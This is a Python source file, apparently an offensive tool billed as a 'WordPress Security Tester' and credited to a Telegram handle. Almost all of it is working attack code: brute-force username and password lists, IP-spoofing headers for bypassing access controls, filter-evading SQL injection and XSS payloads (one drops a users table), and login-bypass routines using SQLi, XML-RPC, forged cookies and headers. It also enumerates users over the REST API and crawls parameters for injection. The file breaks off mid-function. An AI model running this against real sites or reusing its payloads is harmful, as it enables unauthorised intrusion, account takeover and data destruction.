#!/usr/bin/env python3
"""
WordPress Security Tester v5.0 - Ultimate Edition
Advanced WordPress Security Assessment Tool with Bypass Techniques
Created by: @silent_mimi
Telegram: @silent_mimi
"""

import requests
import urllib.parse
import re
import os
import sys
import json
import time
import threading
import random
import hashlib
import base64
import string
from datetime import datetime
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed
import colorama
from colorama import Fore, Style, Back
import socket
import ssl
import ipaddress
import http.client

# حذف import dns.resolver و جایگزینی آن

# Initialize colorama
colorama.init(autoreset=True)

# Suppress warnings
try:
    from urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except:
    pass

class WordPressSecurityTester:
    def __init__(self, base_url, proxies=None, user_agent=None, delay=0, timeout=20):
        self.base_url = base_url.rstrip('/')
        self.proxies = proxies
        self.user_agent = user_agent or self.get_random_user_agent()
        self.delay = delay
        self.timeout = timeout
        self.session = requests.Session()
        self.lock = threading.Lock()
        
        # Creator info
        self.creator = "@silent_mimi"
        self.telegram = "@silent_mimi"
        
        # WordPress detection
        self.is_wordpress = False
        self.wp_version = "Unknown"
        self.wp_paths = self.get_wp_paths()
        
        # Advanced bypass techniques
        self.bypass_headers = self.generate_bypass_headers()
        self.encoded_payloads = self.generate_encoded_payloads()
        
        # Results storage
        self.results = self.init_results_structure()
        
        # Enhanced wordlists
        self.username_list = self.generate_username_list()
        self.password_list = self.generate_password_list()
        
        # Configuration
        self.max_workers = 15
        self.max_attempts = 500
        self.stop_on_success = True
        self.retry_count = 3
        
        # Output directories
        self.setup_directories()
        
        # Session configuration
        self.configure_session()
        
        # Test counters
        self.test_id = 0

    def get_random_user_agent(self):
        """Generate random User-Agent"""
        agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (Linux; Android 13; SM-S901U) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
            "Googlebot/2.1 (+http://www.google.com/bot.html)",
            "Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)"
        ]
        return random.choice(agents)

    def get_wp_paths(self):
        """Get WordPress paths with variations"""
        return {
            'login': ['/wp-login.php', '/login', '/admin', '/wp-admin', '/wp-login', '/dashboard'],
            'admin': ['/wp-admin/', '/admin/', '/dashboard/', '/wp-admin/index.php'],
            'xmlrpc': ['/xmlrpc.php', '/xmlrpc', '/wp-xmlrpc.php'],
            'rest_api': ['/wp-json/wp/v2/', '/wp-json/', '/?rest_route=/wp/v2/'],
            'admin_ajax': ['/wp-admin/admin-ajax.php', '/admin-ajax.php'],
            'install': ['/wp-admin/install.php', '/install.php'],
            'upgrade': ['/wp-admin/upgrade.php', '/upgrade.php'],
            'signup': ['/wp-signup.php', '/signup.php'],
            'trackback': ['/wp-trackback.php', '/trackback.php'],
            'comments': ['/wp-comments-post.php', '/comments-post.php'],
            'wp_cron': ['/wp-cron.php', '/cron.php'],
            'wp_mail': ['/wp-mail.php', '/mail.php'],
            'feed': ['/feed/', '/feed/rss/', '/feed/atom/'],
            'content': ['/wp-content/', '/content/', '/assets/'],
            'includes': ['/wp-includes/', '/includes/']
        }

    def generate_bypass_headers(self):
        """Generate headers for bypassing security"""
        return [
            {'X-Forwarded-For': '127.0.0.1'},
            {'X-Real-IP': '127.0.0.1'},
            {'X-Originating-IP': '127.0.0.1'},
            {'X-Remote-IP': '127.0.0.1'},
            {'X-Remote-Addr': '127.0.0.1'},
            {'X-Client-IP': '127.0.0.1'},
            {'X-Host': '127.0.0.1'},
            {'X-Forwarded-Host': '127.0.0.1'},
            {'X-Custom-IP-Authorization': '127.0.0.1'},
            {'CF-Connecting-IP': '127.0.0.1'},
            {'True-Client-IP': '127.0.0.1'},
            {'X-WP-Nonce': 'test123'},
            {'X-CSRF-Token': 'test123'},
            {'X-Requested-With': 'XMLHttpRequest'},
            {'X-Ajax-Request': 'true'},
            {'Origin': self.base_url},
            {'Referer': self.base_url},
            {'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8'},
            {'Accept-Language': 'en-US,en;q=0.5'},
            {'Accept-Encoding': 'gzip, deflate, br'},
            {'DNT': '1'},
            {'Connection': 'keep-alive'},
            {'Upgrade-Insecure-Requests': '1'},
            {'Cache-Control': 'max-age=0'},
            {'TE': 'Trailers'}
        ]

    def generate_encoded_payloads(self):
        """Generate encoded payloads for bypassing filters"""
        payloads = []
        
        # SQL Injection payloads with encoding
        sql_payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "' UNION SELECT null--",
            "' AND SLEEP(5)--",
            "'; DROP TABLE users--",
            "' OR EXISTS(SELECT * FROM users)--",
            "' OR ASCII(SUBSTRING(@@version,1,1))>0--",
            "' OR 1=1#",
            "' OR 'a'='a",
            "' OR 1=1/*"
        ]
        
        for payload in sql_payloads:
            payloads.extend([
                payload,
                urllib.parse.quote(payload),
                urllib.parse.quote_plus(payload),
                base64.b64encode(payload.encode()).decode(),
                payload.encode().hex() if hasattr(payload, 'encode') else '',
                ''.join([f'%{ord(c):02x}' for c in payload]),
                payload.replace("'", "\\'"),
                payload.replace("'", "''"),
                payload.replace(" ", "/**/"),
                payload.replace("OR", "Or"),
                payload.replace("AND", "And"),
                payload.replace("SELECT", "SeLeCt"),
                payload.replace("UNION", "UnIoN"),
                payload.replace("FROM", "FrOm")
            ])
        
        # XSS payloads with encoding
        xss_payloads = [
            '<script>alert("XSS")</script>',
            '"><script>alert("XSS")</script>',
            'javascript:alert("XSS")',
            'onload=alert("XSS")',
            '<img src=x onerror=alert("XSS")>',
            '<svg onload=alert("XSS")>',
            '<body onload=alert("XSS")>',
            '<iframe src="javascript:alert(\'XSS\')">'
        ]
        
        for payload in xss_payloads:
            payloads.extend([
                payload,
                urllib.parse.quote(payload),
                payload.replace('<', '&lt;').replace('>', '&gt;'),
                payload.replace('<', '%3C').replace('>', '%3E'),
                base64.b64encode(payload.encode()).decode(),
                payload.replace('alert', 'al'+'ert'),
                payload.replace('script', 'scr'+'ipt')
            ])
        
        return list(set([p for p in payloads if p]))

    def init_results_structure(self):
        """Initialize comprehensive results structure"""
        return {
            "target": self.base_url,
            "creator": self.creator,
            "telegram": self.telegram,
            "scan_date": datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            "wordpress_info": {
                "detected": False,
                "version": "Unknown",
                "paths_found": [],
                "plugins": [],
                "themes": []
            },
            "security_tests": {
                "authentication": [],
                "authorization": [],
                "injection": [],
                "xss": [],
                "file_inclusion": [],
                "directory_traversal": [],
                "information_disclosure": [],
                "misconfiguration": [],
                "bypass_tests": []
            },
            "vulnerabilities": {
                "critical": [],
                "high": [],
                "medium": [],
                "low": [],
                "info": []
            },
            "credentials": {
                "found": [],
                "valid_usernames": []
            },
            "statistics": {
                "tests_performed": 0,
                "vulnerabilities_found": 0,
                "success_rate": 0,
                "scan_duration": 0
            },
            "recommendations": [],
            "raw_data": []
        }

    def generate_username_list(self):
        """Generate comprehensive username list"""
        base_users = [
            'admin', 'administrator', 'wordpress', 'wpadmin', 'superadmin',
            'manager', 'webmaster', 'sysadmin', 'root', 'webadmin',
            'siteadmin', 'blogadmin', 'admin1', 'admin2', 'admin3',
            'user', 'user1', 'user2', 'user3', 'test', 'test1', 'test2',
            'demo', 'demo1', 'demo2', 'guest', 'guest1', 'guest2',
            'editor', 'author', 'contributor', 'subscriber', 'moderator'
        ]
        
        # Generate variations
        variations = []
        for user in base_users:
            variations.extend([
                user,
                f"{user}123",
                f"{user}2024",
                f"{user}@123",
                f"{user}_admin",
                f"wp_{user}",
                f"{user}01",
                f"{user}02",
                f"{user}1",
                f"{user}2",
                user.upper(),
                user.capitalize(),
                f"{user}!"
            ])
        
        # Add common names
        common_names = [
            'john', 'jane', 'smith', 'jones', 'brown', 'davis', 'miller',
            'wilson', 'moore', 'taylor', 'anderson', 'thomas', 'jackson',
            'white', 'harris', 'martin', 'thompson', 'garcia', 'martinez'
        ]
        
        for name in common_names:
            variations.extend([
                name,
                f"{name}123",
                f"{name}2024",
                f"admin_{name}",
                f"{name}_admin"
            ])
        
        return list(set(variations))

    def generate_password_list(self):
        """Generate comprehensive password list"""
        passwords = [
            # Basic and common
            'admin', 'admin123', 'password', '123456', 'wordpress', 'qwerty',
            'letmein', 'welcome', 'monkey', 'password123', '12345678', '123456789',
            
            # Year patterns
            'admin2024', 'admin2023', 'admin2022', 'password2024', 'password2023',
            
            # Special patterns
            'Admin@123', 'Admin#123', 'Admin$123', 'P@ssw0rd', 'P@ssword123',
            
            # Common variations
            'administrator', 'wpadmin', 'superadmin', 'test123', 'demo123',
            
            # Number sequences
            '1234567890', '987654321', '11111111', '22222222', '33333333',
            
            # Keyboard patterns
            'qwertyuiop', 'asdfghjkl', '1q2w3e4r', '1qaz2wsx',
            
            # Simple combinations
            'admin01', 'admin02', 'user01', 'user02', 'test01', 'test02',
            
            # Company related
            'company123', 'business123', 'office123', 'corporate123',
            
            # Tech related
            'server123', 'network123', 'database123', 'cloud123',
            
            # Location based
            'london123', 'paris123', 'newyork123', 'tokyo123',
            
            # Season/Month
            'summer123', 'winter123', 'january123', 'december123',
            
            # Common phrases
            'letmeinplease', 'welcomehome', 'passwordplease',
            
            # Very weak
            '123', '1234', '12345', 'abc', 'abc123', 'pass', 'pass123'
        ]
        
        # Generate additional variations
        additional = []
        for pwd in passwords[:50]:  # Limit to first 50 for variations
            additional.extend([
                pwd,
                pwd.upper(),
                pwd.capitalize(),
                f"{pwd}!",
                f"{pwd}@",
                f"{pwd}#",
                f"{pwd}$",
                f"{pwd}1",
                f"{pwd}12",
                f"{pwd}123",
                f"_{pwd}_",
                f".{pwd}.",
                f"-{pwd}-"
            ])
        
        return list(set(passwords + additional))

    def setup_directories(self):
        """Setup output directories"""
        self.output_dir = os.path.join(os.getcwd(), "wp_security_scan")
        os.makedirs(self.output_dir, exist_ok=True)
        
        subdirs = ['wordlists', 'reports', 'logs', 'screenshots', 'data']
        for subdir in subdirs:
            os.makedirs(os.path.join(self.output_dir, subdir), exist_ok=True)

    def configure_session(self):
        """Configure HTTP session with bypass techniques"""
        self.session.headers.update({
            'User-Agent': self.user_agent,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'Cache-Control': 'no-cache',
            'Pragma': 'no-cache'
        })
        
        if self.proxies:
            self.session.proxies.update(self.proxies)
        
        # Disable SSL verification for testing
        self.session.verify = False

    def print_banner(self):
        """Display advanced banner"""
        banner = f"""
{Fore.CYAN}
╔══════════════════════════════════════════════════════════════════════════════╗
║                    WORDPRESS SECURITY TESTER v5.0                           ║
║                     Ultimate Security Assessment Tool                        ║
║                       Created by: {self.creator}                            ║
║                       Telegram: {self.telegram}                             ║
║                       Advanced Bypass Techniques                            ║
╚══════════════════════════════════════════════════════════════════════════════╝
{Style.RESET_ALL}
{Fore.YELLOW}Target:{Fore.WHITE} {self.base_url}
{Fore.YELLOW}Time:{Fore.WHITE} {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
{Fore.YELLOW}User Agent:{Fore.WHITE} {self.user_agent[:50]}...
{Fore.YELLOW}Proxy:{Fore.WHITE} {self.proxies if self.proxies else 'None'}
{Fore.YELLOW}Delay:{Fore.WHITE} {self.delay}s
{Fore.YELLOW}Workers:{Fore.WHITE} {self.max_workers}
{Fore.YELLOW}Bypass Headers:{Fore.WHITE} {len(self.bypass_headers)}
{Style.RESET_ALL}
        """
        print(banner)

    def print_test_header(self, test_name, description=""):
        """Print test header with ID"""
        self.test_id += 1
        print(f"\n{Fore.CYAN}╔{'═' * 70}╗")
        print(f"║ {Fore.WHITE}TEST {self.test_id:03d}: {test_name:58}{Fore.CYAN} ║")
        if description:
            print(f"║ {Fore.YELLOW}{description:68}{Fore.CYAN} ║")
        print(f"╚{'═' * 70}╝{Style.RESET_ALL}")

    def print_result(self, level, message, url="", details="", payload="", vulnerability_type=""):
        """Print test result with colors and logging"""
        timestamp = datetime.now().strftime("%H:%M:%S")
        
        if level == "CRITICAL":
            color = Fore.RED + Style.BRIGHT
            symbol = "🔥"
            self.results["vulnerabilities"]["critical"].append(message)
        elif level == "HIGH":
            color = Fore.RED
            symbol = "⚠"
            self.results["vulnerabilities"]["high"].append(message)
        elif level == "MEDIUM":
            color = Fore.YELLOW
            symbol = "⚠"
            self.results["vulnerabilities"]["medium"].append(message)
        elif level == "LOW":
            color = Fore.BLUE
            symbol = "ℹ"
            self.results["vulnerabilities"]["low"].append(message)
        elif level == "SUCCESS":
            color = Fore.GREEN
            symbol = "✓"
        elif level == "INFO":
            color = Fore.CYAN
            symbol = "ℹ"
            self.results["vulnerabilities"]["info"].append(message)
        else:
            color = Fore.WHITE
            symbol = "•"
        
        self.results["statistics"]["tests_performed"] += 1
        
        # Construct result line
        result_line = f"{Fore.WHITE}[{timestamp}] {color}[{symbol}] {message}{Style.RESET_ALL}"
        
        if url:
            result_line += f"\n     {Fore.CYAN}↳ URL: {url}{Style.RESET_ALL}"
        
        if details:
            result_line += f"\n     {Fore.WHITE}↳ Details: {details}{Style.RESET_ALL}"
        
        if payload:
            result_line += f"\n     {Fore.MAGENTA}↳ Payload: {payload}{Style.RESET_ALL}"
        
        if vulnerability_type:
            result_line += f"\n     {Fore.RED}↳ Type: {vulnerability_type}{Style.RESET_ALL}"
        
        print(result_line)
        
        # Store in raw data
        self.results["raw_data"].append({
            "timestamp": timestamp,
            "level": level,
            "message": message,
            "url": url,
            "details": details,
            "payload": payload,
            "type": vulnerability_type
        })
        
        # Log to file
        self.log_to_file(f"[{timestamp}] [{level}] {message}")

    def log_to_file(self, message):
        """Log message to file"""
        log_file = os.path.join(self.output_dir, "logs", "scan.log")
        try:
            with open(log_file, 'a', encoding='utf-8') as f:
                f.write(f"{message}\n")
        except:
            pass

    def send_request(self, url, method="GET", data=None, headers=None, retry=True):
        """Send HTTP request with advanced bypass techniques"""
        for attempt in range(self.retry_count if retry else 1):
            try:
                # Add delay
                if self.delay > 0:
                    time.sleep(self.delay)
                
                # Prepare headers with bypass techniques
                req_headers = self.session.headers.copy()
                
                # Add random bypass headers
                if random.random() > 0.5:  # 50% chance to add bypass headers
                    bypass_header = random.choice(self.bypass_headers)
                    req_headers.update(bypass_header)
                
                # Add custom headers if provided
                if headers:
                    req_headers.update(headers)
                
                # Rotate User-Agent
                req_headers['User-Agent'] = self.get_random_user_agent()
                
                # Prepare request
                kwargs = {
                    'headers': req_headers,
                    'timeout': self.timeout,
                    'verify': False,
                    'allow_redirects': False
                }
                
                if method.upper() == "POST":
                    response = self.session.post(url, data=data, **kwargs)
                elif method.upper() == "PUT":
                    response = self.session.put(url, data=data, **kwargs)
                elif method.upper() == "DELETE":
                    response = self.session.delete(url, **kwargs)
                elif method.upper() == "HEAD":
                    response = self.session.head(url, **kwargs)
                else:
                    response = self.session.get(url, **kwargs)
                
                return response
                
            except requests.exceptions.Timeout:
                if attempt < self.retry_count - 1:
                    continue
                return None
            except requests.exceptions.ConnectionError:
                if attempt < self.retry_count - 1:
                    time.sleep(1)
                    continue
                return None
            except Exception as e:
                if attempt < self.retry_count - 1:
                    time.sleep(0.5)
                    continue
                return None
        
        return None

    def detect_wordpress_advanced(self):
        """Advanced WordPress detection with multiple techniques"""
        self.print_test_header("Advanced WordPress Detection", "Multiple detection techniques")
        
        detection_methods = [
            self.detect_by_robots,
            self.detect_by_headers,
            self.detect_by_content,
            self.detect_by_files,
            self.detect_by_meta,
            self.detect_by_scripts
        ]
        
        wp_indicators = []
        
        for method in detection_methods:
            try:
                indicators = method()
                if indicators:
                    wp_indicators.extend(indicators)
            except:
                pass
        
        if wp_indicators:
            self.is_wordpress = True
            self.results["wordpress_info"]["detected"] = True
            self.results["wordpress_info"]["paths_found"] = wp_indicators
            
            # Extract version
            self.extract_wp_version()
            
            self.print_result("SUCCESS", f"WordPress Detected", self.base_url, 
                            f"Found {len(wp_indicators)} indicators")
            self.print_result("INFO", f"WordPress Version: {self.wp_version}")
            
            return True
        else:
            self.print_result("INFO", "WordPress not detected or hidden", self.base_url)
            return False

    def detect_by_robots(self):
        """Detect WordPress via robots.txt"""
        indicators = []
        robots_url = self.base_url + '/robots.txt'
        response = self.send_request(robots_url)
        
        if response and response.status_code == 200:
            content = response.text.lower()
            wp_patterns = ['wp-', 'wordpress', 'wp-content', 'wp-includes']
            for pattern in wp_patterns:
                if pattern in content:
                    indicators.append(f"robots.txt: {pattern}")
        
        return indicators

    def detect_by_headers(self):
        """Detect WordPress via HTTP headers"""
        indicators = []
        response = self.send_request(self.base_url)
        
        if response:
            headers = str(response.headers).lower()
            wp_patterns = ['x-powered-by: wordpress', 'wp-', 'wordpress']
            for pattern in wp_patterns:
                if pattern in headers:
                    indicators.append(f"headers: {pattern}")
        
        return indicators

    def detect_by_content(self):
        """Detect WordPress via page content"""
        indicators = []
        response = self.send_request(self.base_url)
        
        if response and response.status_code == 200:
            content = response.text.lower()
            
            # Check for WordPress patterns
            patterns = [
                ('wp-content', 'wp-content directory'),
                ('wp-includes', 'wp-includes directory'),
                ('wp-json', 'REST API'),
                ('wp-admin', 'Admin panel'),
                ('xmlrpc.php', 'XML-RPC'),
                ('wordpress', 'WordPress text')
            ]
            
            for pattern, description in patterns:
                if pattern in content:
                    indicators.append(f"content: {description}")
            
            # Check for generator meta tag
            if 'generator" content="wordpress' in content:
                indicators.append("content: WordPress generator tag")
        
        return indicators

    def detect_by_files(self):
        """Detect WordPress via common files"""
        indicators = []
        
        common_files = [
            '/wp-login.php',
            '/readme.html',
            '/license.txt',
            '/wp-config-sample.php',
            '/wp-admin/install.php'
        ]
        
        for file_path in common_files:
            file_url = self.base_url + file_path
            response = self.send_request(file_url)
            
            if response and response.status_code == 200:
                indicators.append(f"file: {file_path}")
        
        return indicators

    def detect_by_meta(self):
        """Detect WordPress via meta tags"""
        indicators = []
        response = self.send_request(self.base_url)
        
        if response and response.status_code == 200:
            soup = BeautifulSoup(response.text, 'html.parser')
            
            # Check meta generator
            meta_gen = soup.find('meta', attrs={'name': 'generator'})
            if meta_gen and 'wordpress' in meta_gen.get('content', '').lower():
                indicators.append("meta: WordPress generator")
            
            # Check for WordPress classes
            wp_classes = ['wp-', 'wordpress', 'admin-bar']
            for tag in soup.find_all(class_=True):
                classes = ' '.join(tag.get('class', []))
                for wp_class in wp_classes:
                    if wp_class in classes.lower():
                        indicators.append(f"class: {wp_class}")
        
        return indicators

    def detect_by_scripts(self):
        """Detect WordPress via script references"""
        indicators = []
        response = self.send_request(self.base_url)
        
        if response and response.status_code == 200:
            soup = BeautifulSoup(response.text, 'html.parser')
            
            # Check script and link tags
            for tag in soup.find_all(['script', 'link']):
                src = tag.get('src', '') or tag.get('href', '')
                if src and 'wp-' in src.lower():
                    indicators.append(f"script: {src[:50]}")
        
        return indicators

    def extract_wp_version(self):
        """Extract WordPress version"""
        response = self.send_request(self.base_url)
        if not response:
            return
        
        content = response.text
        
        # Try multiple version patterns
        version_patterns = [
            r'generator" content="WordPress (\d+\.\d+(?:\.\d+)?)',
            r'wp-includes/js/wp-embed\.js\?ver=(\d+\.\d+(?:\.\d+)?)',
            r'wp-includes/css/dist/block-library/style\.min\.css\?ver=(\d+\.\d+(?:\.\d+)?)',
            r'WordPress (\d+\.\d+(?:\.\d+)?)',
            r'wp-includes/js/jquery/jquery\.js\?ver=(\d+\.\d+(?:\.\d+)?)'
        ]
        
        for pattern in version_patterns:
            match = re.search(pattern, content, re.IGNORECASE)
            if match:
                self.wp_version = match.group(1)
                self.results["wordpress_info"]["version"] = self.wp_version
                break

    def test_login_bypass(self):
        """Test login bypass techniques"""
        self.print_test_header("Login Bypass Tests", "Advanced authentication bypass techniques")
        
        bypass_methods = [
            self.bypass_login_with_sql,
            self.bypass_login_with_xmlrpc,
            self.bypass_login_with_rest,
            self.bypass_login_with_admin_ajax,
            self.bypass_login_with_redirect,
            self.bypass_login_with_cookies
        ]
        
        for method in bypass_methods:
            try:
                method()
            except:
                pass

    def bypass_login_with_sql(self):
        """Attempt login bypass with SQL injection"""
        login_url = self.base_url + '/wp-login.php'
        
        # SQL injection payloads for login bypass
        sql_payloads = [
            ("admin' OR '1'='1", "Basic SQLi"),
            ("admin' OR 1=1--", "Comment bypass"),
            ("' OR EXISTS(SELECT * FROM wp_users)--", "Exists check"),
            ("admin'#", "Hash comment"),
            ("' OR 'a'='a", "Always true")
        ]
        
        for username, payload_desc in sql_payloads:
            data = {
                'log': username,
                'pwd': 'anything',
                'wp-submit': 'Log In',
                'redirect_to': self.base_url + '/wp-admin/',
                'testcookie': '1'
            }
            
            response = self.send_request(login_url, method="POST", data=data)
            
            if response:
                # Check for successful login indicators
                if 'wp-admin' in response.headers.get('Location', '') or \
                   'wordpress_logged_in' in str(response.headers.get('Set-Cookie', '')):
                    self.print_result("CRITICAL", "Login bypass via SQL injection successful", 
                                    login_url, payload_desc, username, "Authentication Bypass")
                    return True
        
        self.print_result("INFO", "SQL injection login bypass attempts failed", login_url)
        return False

    def bypass_login_with_xmlrpc(self):
        """Attempt login bypass via XML-RPC"""
        xmlrpc_url = self.base_url + '/xmlrpc.php'
        
        # Check if XML-RPC is enabled
        response = self.send_request(xmlrpc_url)
        if not response or 'XML-RPC' not in response.text:
            self.print_result("INFO", "XML-RPC not available for login bypass", xmlrpc_url)
            return False
        
        # Try wp.getUsersBlogs method with invalid credentials
        payload = """<?xml version="1.0"?>
<methodCall>
<methodName>wp.getUsersBlogs</methodName>
<params>
<param><value><string>admin</string></value></param>
<param><value><string>password</string></value></param>
</params>
</methodCall>"""
        
        response = self.send_request(xmlrpc_url, method="POST", data=payload,
                                   headers={'Content-Type': 'text/xml'})
        
        if response and 'faultCode' not in response.text:
            self.print_result("HIGH", "XML-RPC authentication may be vulnerable", 
                            xmlrpc_url, "", payload, "Authentication Bypass")
            return True
        
        return False

    def bypass_login_with_rest(self):
        """Attempt login bypass via REST API"""
        rest_url = self.base_url + '/wp-json/wp/v2/users'
        
        # Try to access user list without authentication
        response = self.send_request(rest_url)
        
        if response and response.status_code == 200:
            try:
                users = response.json()
                if isinstance(users, list) and len(users) > 0:
                    self.print_result("HIGH", "REST API user enumeration possible", 
                                    rest_url, f"Found {len(users)} users", "", "Information Disclosure")
                    
                    # Try to get user by ID
                    user_id_url = rest_url + '/1'
                    user_response = self.send_request(user_id_url)
                    
                    if user_response and user_response.status_code == 200:
                        self.print_result("HIGH", "REST API user data accessible", 
                                        user_id_url, "User information exposed", "", "Information Disclosure")
                        return True
            except:
                pass
        
        return False

    def bypass_login_with_admin_ajax(self):
        """Attempt login bypass via admin-ajax.php"""
        ajax_url = self.base_url + '/wp-admin/admin-ajax.php'
        
        # Test common AJAX actions without authentication
        ajax_actions = [
            ('heartbeat', 'nop'),
            ('get-revision-diffs', 'nop'),
            ('query-attachments', 'nop')
        ]
        
        for action, callback in ajax_actions:
            data = {'action': action, 'callback': callback}
            response = self.send_request(ajax_url, method="POST", data=data)
            
            if response and response.status_code == 200:
                if '0' not in response.text and '-1' not in response.text:
                    self.print_result("MEDIUM", f"AJAX action '{action}' may be accessible", 
                                    ajax_url, "", str(data), "Authentication Bypass")
                    return True
        
        return False

    def bypass_login_with_redirect(self):
        """Attempt login bypass via redirect manipulation"""
        admin_url = self.base_url + '/wp-admin/'
        
        # Try direct access with various headers
        bypass_attempts = [
            {'X-Forwarded-For': '127.0.0.1'},
            {'X-Real-IP': '127.0.0.1'},
            {'X-WP-Nonce': 'test123'},
            {'X-Requested-With': 'XMLHttpRequest'}
        ]
        
        for headers in bypass_attempts:
            response = self.send_request(admin_url, headers=headers)
            
            if response and response.status_code == 200:
                if 'wp-admin' in response.text.lower() or 'dashboard' in response.text.lower():
                    self.print_result("HIGH", "Admin panel bypass with custom headers", 
                                    admin_url, f"Headers: {headers}", "", "Authorization Bypass")
                    return True
        
        return False

    def bypass_login_with_cookies(self):
        """Attempt login bypass via cookie manipulation"""
        login_url = self.base_url + '/wp-login.php'
        
        # Try with various cookie values
        cookie_attempts = [
            {'wordpress_test_cookie': 'WP+Cookie+check'},
            {'wordpress_logged_in': 'admin%7C1234567890%7Cabcdef123456'},
            {'wp-settings': '1'},
            {'wp-settings-time': '1234567890'}
        ]
        
        for cookies in cookie_attempts:
            self.session.cookies.update(cookies)
            response = self.send_request(login_url)
            
            if response and ('wp-admin' in response.url or 'dashboard' in response.text.lower()):
                self.print_result("HIGH", "Possible cookie-based authentication bypass", 
                                login_url, f"Cookies: {cookies}", "", "Authentication Bypass")
                return True
        
        return False

    def test_sql_injection_advanced(self):
        """Advanced SQL injection testing with bypass techniques"""
        self.print_test_header("Advanced SQL Injection Tests", "Multiple bypass techniques")
        
        # Find parameters dynamically
        parameters = self.extract_parameters()
        
        if not parameters:
            self.print_result("INFO", "No parameters found for SQL injection testing")
            return
        
        # Test each parameter with advanced payloads
        tested_params = 0
        vulnerabilities_found = 0
        
        for url, param_name, param_value in parameters[:20]:  # Limit to 20 parameters
            tested_params += 1
            
            # Test with different payloads
            payload_results = self.test_parameter_sql(url, param_name, param_value)
            
            if payload_results:
                vulnerabilities_found += 1
            
            # Small delay to avoid rate limiting
            time.sleep(0.1)
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", f"No SQL injection vulnerabilities found in {tested_params} parameters")

    def extract_parameters(self):
        """Extract parameters from the website"""
        parameters = []
        
        # Get main page
        response = self.send_request(self.base_url)
        if not response:
            return parameters
        
        soup = BeautifulSoup(response.text, 'html.parser')
        
        # Find all links with parameters
        links = soup.find_all('a', href=True)
        for link in links[:50]:  # Limit to 50 links
            href = link['href']
            
            # Convert relative URLs to absolute
            if href.startswith('/'):
                href = self.base_url + href
            elif not href.startswith('http'):
                continue
            
            # Extract parameters
            if '?' in href:
                base_url = href.split('?')[0]
                query_string = href.split('?')[1]
                
                # Parse parameters
                for param in query_string.split('&'):
                    if '=' in param:
                        param_name = param.split('=')[0]
                        param_value = param.split('=')[1] if len(param.split('=')) > 1 else ''
                        
                        if param_name and len(param_name) < 50:  # Reasonable length
                            parameters.append((base_url, param_name, param_value))
        
        # Also check forms
        forms = soup.find_all('form')
        for form in forms[:10]:  # Limit to 10 forms
            action = form.get('action', '')
            if action:
                if action.startswith('/'):
                    action_url = self.base_url + action
                elif not action.startswith('http'):
                    action_url = self.base_url + '/' + action
                else:
                    action_url = action
                
                # Get form method
                method = form.get('method', 'get').lower()
                
                # Get form inputs
                inputs = form.find_all('input')
                for inp in inputs:
                    name = inp.get('name', '')
                    if name:
                        parameters.append((action_url, name, method))
        
        return list(set(parameters))

    def test_parameter_sql(self, url, param_name, param_value):
        """Test a single parameter for SQL injection"""
        vulnerabilities = []
        
        # Advanced payloads with bypass techniques
        payload_groups = [
            # Basic SQLi
            [
                "' OR '1'='1",
                "' OR 1=1--",
                "' OR 1=1#",
                "' OR 'a'='a"
            ],
            
            # Time-based SQLi
            [
                "' AND SLEEP(5)--",
                "' OR SLEEP(5)--",
                "'; WAITFOR DELAY '00:00:05'--",
                "' OR pg_sleep(5)--"
            ],
            
            # Union-based SQLi
            [
                "' UNION SELECT null--",
                "' UNION SELECT 1,2,3--",
                "' UNION SELECT @@version--"
            ],
            
            # Error-based SQLi
            [
                "' AND 1=CONVERT(int, @@version)--",
                "' OR 1=1 AND 1=2--",
                "' OR (SELECT * FROM (SELECT(SLEEP(5)))a)--"
            ],
            
            # Blind SQLi
            [
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                "' OR (SELECT 1 FROM (SELECT SLEEP(5))a)--",
                "' AND (SELECT 1 FROM (SELECT SLEEP(5))a)--"
            ]
        ]
        
        # Test each payload group
        for group_index, payloads in enumerate(payload_groups):
            for payload in payloads:
                # Create test URL
                if '?' in url:
                    test_url = f"{url}&{param_name}={urllib.parse.quote(payload)}"
                else:
                    test_url = f"{url}?{param_name}={urllib.parse.quote(payload)}"
                
                # Send request
                start_time = time.time()
                response = self.send_request(test_url)
                elapsed_time = time.time() - start_time
                
                if not response:
                    continue
                
                # Check for SQL errors
                sql_errors = [
                    'sql syntax',
                    'mysql_fetch',
                    'mysql_query',
                    'mysqli_fetch',
                    'pg_exec',
                    'postgresql',
                    'ora-',
                    'microsoft ole db',
                    'unclosed quotation',
                    'syntax error',
                    'sqlite',
                    'warning: mysql',
                    'you have an error in your sql',
                    'division by zero'
                ]
                
                # Check for time-based SQLi
                if 'sleep' in payload.lower() or 'waitfor' in payload.lower():
                    if elapsed_time > 4:  # Significant delay
                        self.print_result("HIGH", f"Time-based SQL injection detected", 
                                        test_url, f"Parameter: {param_name}", payload, "SQL Injection")
                        vulnerabilities.append((param_name, "Time-based"))
                        break
                
                # Check for error-based SQLi
                for error in sql_errors:
                    if error in response.text.lower():
                        self.print_result("HIGH", f"Error-based SQL injection detected", 
                                        test_url, f"Parameter: {param_name}", payload, "SQL Injection")
